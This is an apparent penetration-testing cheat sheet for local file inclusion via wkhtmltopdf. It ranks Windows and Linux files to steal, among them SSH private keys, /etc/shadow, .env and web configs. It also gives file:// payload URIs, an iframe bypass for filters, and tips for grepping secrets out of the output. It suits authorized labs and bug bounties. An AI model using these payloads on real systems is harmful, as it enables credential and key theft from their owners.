## 🔥 Windows — Highest priority (try these first)

1. `C:\Users\`
    
    * Why: lists user profiles; good for finding usernames and home dirs.
        
    * Targets: `C:\Users\Administrator\`, `C:\Users\<user>\`
        
2. `C:\Users\<user>\.ssh\`
    
    * Why: private keys.
        
    * Files: `id_rsa`, `id_ed25519`, `authorized_keys`
        
    * Example URI: `file:///C:/Users/p4yl0ad/.ssh/id_rsa`
        
3. `C:\ProgramData\` and `C:\ProgramData\<app>\`
    
    * Why: service configs, app secrets, scheduled task files.
        
    * Files: `config.json`, `secrets.yml`, `.env`, app-specific configs.
        
4. `C:\xampp\htdocs\` and web roots (`C:\inetpub\wwwroot\`)
    
    * Why: web app configs, DB creds, logs.
        
    * Files: `wp-config.php`, `.env`, `config.php`, `logs/request.log`
        
5. `C:\xampp\htdocs\logs\` (or other web logs)
    
    * Why: may contain uploaded data, tokens, keys, or be writable (enables symlink abuse).
        
    * Files: `request.log`, `access.log`
        
6. `C:\backup\`, `C:\ProgramData\Backup\`, `C:\Windows\Temp\`
    
    * Why: backup copies of sensitive files; scheduled-job outputs.
        
7. `C:\Windows\System32\Tasks` (and `C:\Windows\Tasks`)
    
    * Why: scheduled tasks XML — owner and command used (can reveal accounts or scripts run as SYSTEM).
        
8. `C:\Windows\System32\inetsrv\config\` (or `applicationHost.config`)
    
    * Why: IIS site bindings, app pool identity, stored credentials.
        
9. `C:\Users\Public\`, `C:\Users\<user>\AppData\Roaming\`, `C:\Users\<user>\AppData\Local\`
    
    * Why: user files, configs, exported tokens, leftover secrets.
        
10. `C:\Program Files\` and vendor app directories
    
    * Why: service configs, hardcoded creds in plain text.
        

* * *

## 🔥 Linux — Highest priority (try these first)

1. `/etc/passwd`
    
    * Why: user list (usernames & shells).
        
    * URI: `file:///etc/passwd`
        
2. `/root/.ssh/` and `/home/*/.ssh/`
    
    * Why: private keys.
        
    * Files: `id_rsa`, `authorized_keys`, `id_ed25519`
        
3. `/var/www/` and web app directories (`/var/www/html`, `/srv/www`)
    
    * Why: web config, `.env`, `wp-config.php`.
        
    * Files: `wp-config.php`, `.env`, `config.php`
        
4. `/etc/cron.*`, `/var/spool/cron/crontabs`
    
    * Why: scheduled jobs that may run as root or other privileged users.
        
5. `/etc/` (config dir)
    
    * Why: app and system configs (e.g., `/etc/ssh/sshd_config`, `/etc/nginx/nginx.conf`, `/etc/mysql/my.cnf`).
        
6. `/var/log/`
    
    * Why: access logs, application logs, sometimes leak credentials or tokens (`/var/log/auth.log`, `/var/log/secure`, `/var/log/apache2/access.log`).
        
7. `/proc/self/environ`
    
    * Why: environment variables of the worker — can contain secrets for web processes. (High value but sometimes empty or sanitized.)
        
8. `/etc/shadow`
    
    * Why: hashed passwords (requires local cracking, but high value). May be unreadable depending on permissions.
        
9. `/opt/`, `/usr/local/` and `/home/*/`
    
    * Why: application installs, user files, backup scripts, keys.
        
10. `/root/` and `/var/backups/`
    
    * Why: root-owned files and backup copies that can leak keys or creds.
        

* * *

## ⚙️ Common high-value files (both OSes)

* `*.env`, `config.php`, `wp-config.php`, `application.yml`, `settings.py`
    
* `id_rsa`, `id_ed25519`, `authorized_keys`
    
* Backup scripts: `backup.ps1`, `backup.sh`, `backup.bat`
    
* DB configs: `database.yml`, `my.cnf`, `connectionstrings.config`
    
* Logs: `request.log`, `access.log`, `error.log`
    
* Scheduled task definitions / XML files
    

* * *

## 🧪 Quick LFI payloads (examples)

* Windows user key: `file:///C:/Users/Administrator/.ssh/id_rsa`
    
* Windows web log: `file:///C:/xampp/htdocs/logs/request.log`
    
* Linux passwd: `file:///etc/passwd`
    
* Linux web config: `file:///var/www/html/.env`
    

URL-encode where necessary (spaces, `#`, etc.). Use your redirect wrapper or iframe wrapper.

* * *

## 🔁 Practical tips / strategy

* **Try user keys first** (`.ssh/id_rsa`) — fastest win.
    
* **Next try web configs & .env** in the webroot — likely to contain DB/API secrets.
    
* **Then log files & backup scripts** — may show keys or allow symlink backup abuse.
    
* **Always try scheduled tasks and app config** files — reveal service accounts & run-as users.
    
* **If you get binary or unreadable output**, try other files (e.g., logs, .env). Use `strings` on downloaded PDF/HTML to search for `BEGIN RSA`, `ssh-rsa`, `password`, `DB_`, `BEGIN`, `Administrator`.
    

* * *

## ⚠️ Caveats

* Many files are binary or inaccessible (permissions). LFI via wkhtmltopdf runs in the web-worker context — some paths might be inaccessible or sanitized.
    
* If `file://` is blocked, use iframe wrapper technique: serve an HTML page that embeds `<iframe src="file://...">`.
    
* Always work within authorized scopes (labs, CTFs, bug bounties you’re permitted to test).